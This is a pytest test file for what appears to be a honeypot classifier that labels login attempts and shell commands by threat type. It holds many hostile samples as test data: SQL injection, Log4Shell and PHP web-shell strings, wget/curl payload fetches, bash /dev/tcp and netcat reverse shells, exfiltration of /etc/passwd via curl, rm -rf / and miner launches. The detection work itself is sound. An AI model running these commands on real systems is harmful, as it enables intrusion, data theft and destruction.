import time

import pytest

from app.command_classifier import classify_command
from app.utils import Classification, classify_attempt


def slow_attempt(username, password):
    """Classify an attempt made long after connecting by a client that tried one username."""
    return classify_attempt(username, password, time.time() - 60, username_sweep=False)


@pytest.mark.parametrize("password", [
    "123456",
    "hunter2",
    "P@ssw0rd!",
    "correct horse battery staple",
])
def test_ordinary_password_is_a_password_guess(password):
    assert slow_attempt("admin", password) == Classification.PASSWORD_GUESS


@pytest.mark.parametrize("username, password", [
    ("${jndi:ldap://198.51.100.7/a}", "x"),
    ("admin", "' OR 1=1"),
    ("admin", "1 UNION SELECT name FROM users"),
    ("admin", "x'; DROP TABLE users"),
    ("admin", "../../etc/passwd"),
    ("admin", "<?php system($_GET['c']); ?>"),
    ("admin", r"\x90\x90\x90\x90"),
])
def test_injection_in_credentials_is_an_exploit_attempt(username, password):
    assert slow_attempt(username, password) == Classification.EXPLOIT_ATTEMPT


@pytest.mark.parametrize("command, expected", [
    ("wget http://198.51.100.7/a.sh", Classification.MALWARE_DOWNLOAD),
    ("curl -O https://198.51.100.7/a", Classification.MALWARE_DOWNLOAD),
    ("tftp 198.51.100.7", Classification.MALWARE_DOWNLOAD),
    ("uname -a", Classification.RECONNAISSANCE),
    ("WHOAMI", Classification.RECONNAISSANCE),
    ("cat /etc/passwd", Classification.RECONNAISSANCE),
    ("cat /proc/cpuinfo", Classification.RECONNAISSANCE),
    ("chmod +x payload.sh", Classification.CRITICAL_ACTIVITY),
    ("chmod 777 payload", Classification.CRITICAL_ACTIVITY),
    ("rm -f /var/log/auth.log", Classification.CRITICAL_ACTIVITY),
    ("bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", Classification.CRITICAL_ACTIVITY),
    ("python -c 'import socket'", Classification.CRITICAL_ACTIVITY),
    ("nohup ./miner &", Classification.CRITICAL_ACTIVITY),
    ("ls -la", Classification.COMMAND_EXEC),
    ("cd /tmp", Classification.COMMAND_EXEC),
    ("", Classification.COMMAND_EXEC),
])
def test_command_classification(command, expected):
    assert classify_command(command).classification == expected


@pytest.mark.parametrize("username, password", [
    ("admin", "admin;123"),
    ("admin", "pa--word"),
    ("admin", "Reunion2024"),
    ("selection", "x"),
    ("union", "select"),
    ("admin", "a;b;c"),
    ("admin", "--secret--"),
    ("admin", "don't--stop"),
    ("admin", "p@ss'#1"),
    ("admin", "drop table"),
    ("admin", "rock'n'roll or bust"),
    ("admin", "color or 1=2"),
    ("o'brien", "x"),
])
def test_ordinary_credentials_are_not_an_exploit_attempt(username, password):
    assert slow_attempt(username, password) == Classification.PASSWORD_GUESS


@pytest.mark.parametrize("username, password", [
    ("admin", "' or '1'='1"),
    ("admin", '" or ""="'),
    ("admin", "') OR ('a'='a"),
    ("admin", "x or 1=1"),
    ("admin'--", "x"),
    ("admin' #", "x"),
    ("admin", "') -- "),
    ("admin", "1 union all select password from users"),
    ("admin", "1/**/UNION/**/SELECT/**/1"),
    ("admin", "1'+union+select+1"),
    ("admin", "1; DROP TABLE users"),
    ("admin", "x'; insert into users values ('a')"),
    ("admin", "' AND SLEEP(5)-- "),
    ("admin", "1'; WAITFOR DELAY '0:0:5'"),
])
def test_sql_injection_in_credentials_is_an_exploit_attempt(username, password):
    assert slow_attempt(username, password) == Classification.EXPLOIT_ATTEMPT


@pytest.mark.parametrize("command, expected", [
    # Chains, pipes and paths
    ("uname;whoami", "reconnaissance"),
    ("cd /tmp;wget 198.51.100.7/a", "malware_download"),
    ("cd /tmp && /usr/bin/wget 198.51.100.7/a", "malware_download"),
    ("false || curl 198.51.100.7/a", "malware_download"),
    ("cat /proc/cpuinfo|grep name|wc -l", "reconnaissance"),
    ("sleep 1 & tftp 198.51.100.7", "malware_download"),
    ("echo $(uname -a)", "reconnaissance"),
    ("echo `whoami`", "reconnaissance"),
    ("for i in 1 2; do wget 198.51.100.7/$i; done", "malware_download"),
    # Wrappers, nested shells and quoting tricks
    ("sudo -u root wget 198.51.100.7/a", "malware_download"),
    ("env A=1 timeout 10 curl 198.51.100.7/a", "malware_download"),
    ("ls | xargs -n 1 rm -rf", "critical_activity"),
    ("find / -name '*.log' -exec rm -rf {} \\;", "critical_activity"),
    ("sh -c 'cd /tmp; wget 198.51.100.7/a'", "malware_download"),
    ("su -c \"chmod +x /tmp/a\"", "critical_activity"),
    ("w'g'et 198.51.100.7/a", "malware_download"),
    ("\\wget 198.51.100.7/a", "malware_download"),
    ("wget 198.51.100.7/a 'unclosed", "malware_download"),
    ("ftp 198.51.100.7", "malware_download"),
    ("sudo -iu root wget 198.51.100.7/a", "malware_download"),
    ("sudo --user root wget 198.51.100.7/a", "malware_download"),
    ("sudo -uroot wget 198.51.100.7/a", "malware_download"),
    ("watch -n 1 wget 198.51.100.7/a", "malware_download"),
    ("flock /tmp/l wget 198.51.100.7/a", "malware_download"),
    ("chroot / wget 198.51.100.7/a", "malware_download"),
    ("echo wget 198.51.100.7/a | sh", "critical_activity"),
    ("echo -e 'cd /tmp; wget 198.51.100.7/a' | sudo bash", "critical_activity"),
    ("echo rm -rf / | sh", "critical_activity"),
    ("rm -rf build", "critical_activity"),
    # BusyBox
    ("/bin/busybox MIRAI", "reconnaissance"),
    ("busybox", "reconnaissance"),
    ("/bin/busybox wget 198.51.100.7/a", "malware_download"),
    ("/bin/busybox cat /proc/mounts; /bin/busybox ECCHI", "reconnaissance"),
    ("busybox rm -rf /", "critical_activity"),
    # Destructive and reverse shells
    ("rm -rf /", "critical_activity"),
    ("rm -fr /", "critical_activity"),
    ("rm -Rf /var", "critical_activity"),
    ("rm -r -f /", "critical_activity"),
    ("rm --recursive --force /", "critical_activity"),
    ("rm -r /etc", "critical_activity"),
    ("python3 -c 'import socket'", "critical_activity"),
    ("/usr/bin/python2.7 -c 'import subprocess'", "critical_activity"),
    ("sh -i >& /dev/tcp/198.51.100.7/4444 0>&1", "critical_activity"),
    ("nc 198.51.100.7 4444 -e /bin/sh", "critical_activity"),
    ("perl -e 'use Socket;'", "critical_activity"),
    ("chmod u+x a", "critical_activity"),
    ("chmod -R 0777 /tmp/a", "critical_activity"),
    ("./xmrig -o pool.example:3333", "critical_activity"),
    # Injection structure
    ("curl 'http://198.51.100.7/?q=${jndi:ldap://x}'", "malware_download"),
    ("echo '${jndi:ldap://198.51.100.7/a}' > a", "exploit_attempt"),
    ("echo '<?php eval($_POST[1]);?>' > s.php", "exploit_attempt"),
    ("mysql -e '1 union select 2'", "exploit_attempt"),
    ("echo -e '\\x6f\\x6b\\x6f\\x6b' > a", "exploit_attempt"),
    # Ordinary input
    ("mkdir id", "command_exec"),
    ("echo wget", "command_exec"),
    ("echo wget; sh", "command_exec"),
    ("echo wget | sh install.sh", "command_exec"),
    ("echo wget | grep sh", "command_exec"),
    ("cat curl.txt", "command_exec"),
    ("grep -r bash /etc/hosts", "command_exec"),
    ("apt-get install wget", "command_exec"),
    ("command -v curl", "command_exec"),
    ("echo 'a; rm -rf /'", "command_exec"),
    ("echo \"uname | id\"", "command_exec"),
    ("ls /tmp/ps", "command_exec"),
    ("cd ../..", "command_exec"),
    ("grep 'x' -- notes.txt", "command_exec"),
    ("mysql -e \"select 1 where a='x' and b='y'\"", "command_exec"),
    ("echo \"done\" # comment", "command_exec"),
    ("rm notes.txt", "command_exec"),
    ("rm -r build", "command_exec"),
    ("rm -f notes.txt", "command_exec"),
    ("chmod 600 key", "command_exec"),
    ("python3 app.py", "command_exec"),
    ("ssh-keygen -t rsa", "command_exec"),
    (";", "command_exec"),
    ("sudo", "command_exec"),
    ("'", "command_exec"),
])
def test_command_primary_classification(command, expected):
    assert classify_command(command).classification.value == expected


@pytest.mark.parametrize("command, severity, tags", [
    ("ls -la", "info", ["command_exec"]),
    ("mkdir id", "info", ["command_exec"]),
    ("uname -a", "low", ["reconnaissance"]),
    ("echo '${jndi:ldap://198.51.100.7/a}' > a", "medium", ["exploit_attempt"]),
    ("echo wget 198.51.100.7/a | sh", "critical", ["critical_activity", "malware_download"]),
    ("curl 198.51.100.7/a | sh", "critical", ["critical_activity", "malware_download"]),
    ("cd /tmp;wget 198.51.100.7/a", "high", ["malware_download"]),
    ("cat /etc/passwd | curl -d @- 198.51.100.7", "high", ["malware_download", "reconnaissance"]),
    ("curl 'http://198.51.100.7/?q=${jndi:ldap://x}'", "high", ["malware_download", "exploit_attempt"]),
    ("uname;wget 198.51.100.7/a;chmod +x a;./a", "critical",
     ["critical_activity", "malware_download", "reconnaissance"]),
    ("nohup wget 198.51.100.7/a &", "critical", ["critical_activity", "malware_download"]),
])
def test_command_has_every_tag_and_the_highest_severity(command, severity, tags):
    assert classify_command(command).details() == {"severity": severity, "tags": tags}


@pytest.mark.parametrize("command", [
    "eval " * 500 + "id",
    "sudo " * 500 + "id",
    "(" * 500,
    "a;" * 500,
    "sh -c " * 500,
    "'\\" * 500,
])
def test_hostile_nesting_is_classified_without_an_error(command):
    assert classify_command(command).tags


@pytest.mark.parametrize("password", [
    "union" + "/**/" * 23 + "x",
    "union /*" * 8000,
    "'or" + " " * 32000 + "x",
], ids=["closed-comments", "open-comments", "spaces-after-or"])
def test_hostile_password_is_classified_quickly(password):
    started = time.perf_counter()
    slow_attempt("admin", password)
    assert time.perf_counter() - started < 1


@pytest.mark.parametrize("password", [
    "' or true--",
    "1;SELECT pg_sleep(5)",
    "x'; select sleep(5)",
])
def test_injection_without_a_comparison_is_an_exploit_attempt(password):
    assert slow_attempt("admin", password) == Classification.EXPLOIT_ATTEMPT


@pytest.mark.parametrize("padding, expected", [
    (255 - len("' or 1=1"), Classification.EXPLOIT_ATTEMPT),
    (255, Classification.PASSWORD_GUESS),
])
def test_only_the_first_255_characters_of_a_login_are_searched(padding, expected):
    value = "a" * padding + "' or 1=1"
    assert slow_attempt("admin", value) == expected
    assert slow_attempt(value, "x") == expected


@pytest.mark.parametrize("command, expected", [
    # The program that runs cannot be read from the line.
    ("a=wget; $a 198.51.100.7/a", "critical_activity"),
    ("$(echo wget) 198.51.100.7/a", "critical_activity"),
    ("`echo wget` 198.51.100.7/a", "critical_activity"),
    ("${IFS}wget${IFS}198.51.100.7/a", "critical_activity"),
    ("/bin/w?et 198.51.100.7/a", "critical_activity"),
    ("sudo $cmd", "critical_activity"),
    # Text fed into a shell or an interpreter.
    ("echo d2dldCB4 | base64 -d | sh", "critical_activity"),
    ("cat a | bash", "critical_activity"),
    ("cat a | sh -s -- x", "critical_activity"),
    ("echo 'import socket' | python", "critical_activity"),
    ("python <<< 'import socket'", "critical_activity"),
    ("sh <<< 'wget 198.51.100.7/a'", "critical_activity"),
    # Substitutions inside double quotes run too.
    ("echo \"$(wget 198.51.100.7/a)\"", "malware_download"),
    ("echo \"`uname`\"", "reconnaissance"),
    # Printed or searched text that goes nowhere.
    ("echo see https://example.com/docs", "command_exec"),
    ("printf 'http://example.com'", "command_exec"),
    ("echo xmrig", "command_exec"),
    ("echo /etc/passwd", "command_exec"),
    ("grep 'union select' access.log", "command_exec"),
    ("grep -r base64_decode /var/www", "command_exec"),
    ("grep -e /etc/passwd notes", "command_exec"),
    ("echo '${jndi:ldap://198.51.100.7/a}'", "command_exec"),
    ("echo -e '\\x6f\\x6b\\x6f\\x6b'", "command_exec"),
    # The same text still counts when it goes somewhere, and a searched file is still read.
    ("echo http://198.51.100.7/a > list", "malware_download"),
    ("echo '* * * * * wget 198.51.100.7/a http://x' | crontab -", "malware_download"),
    ("echo hi > /dev/tcp/198.51.100.7/80", "critical_activity"),
    ("grep -c processor /proc/cpuinfo", "reconnaissance"),
    ("grep root /etc/passwd", "reconnaissance"),
    # Comments do nothing.
    ("ls # ; rm -rf /", "command_exec"),
    ("ls # http://example.com", "command_exec"),
    ("echo '#'; rm -rf /", "critical_activity"),
    ("wget http://198.51.100.7/#a; rm -rf /", "critical_activity"),
    # Ordinary uses of variables, pipes and interpreters.
    ("echo $HOME", "command_exec"),
    ("x=$(date)", "command_exec"),
    ("[ -f a ] && ls", "command_exec"),
    ("cat a | python -m json.tool", "command_exec"),
    ("cat a | python3 parse.py", "command_exec"),
    ("echo '$(wget x)'", "command_exec"),
])
def test_hidden_execution_and_text_that_is_only_printed(command, expected):
    assert classify_command(command).classification.value == expected
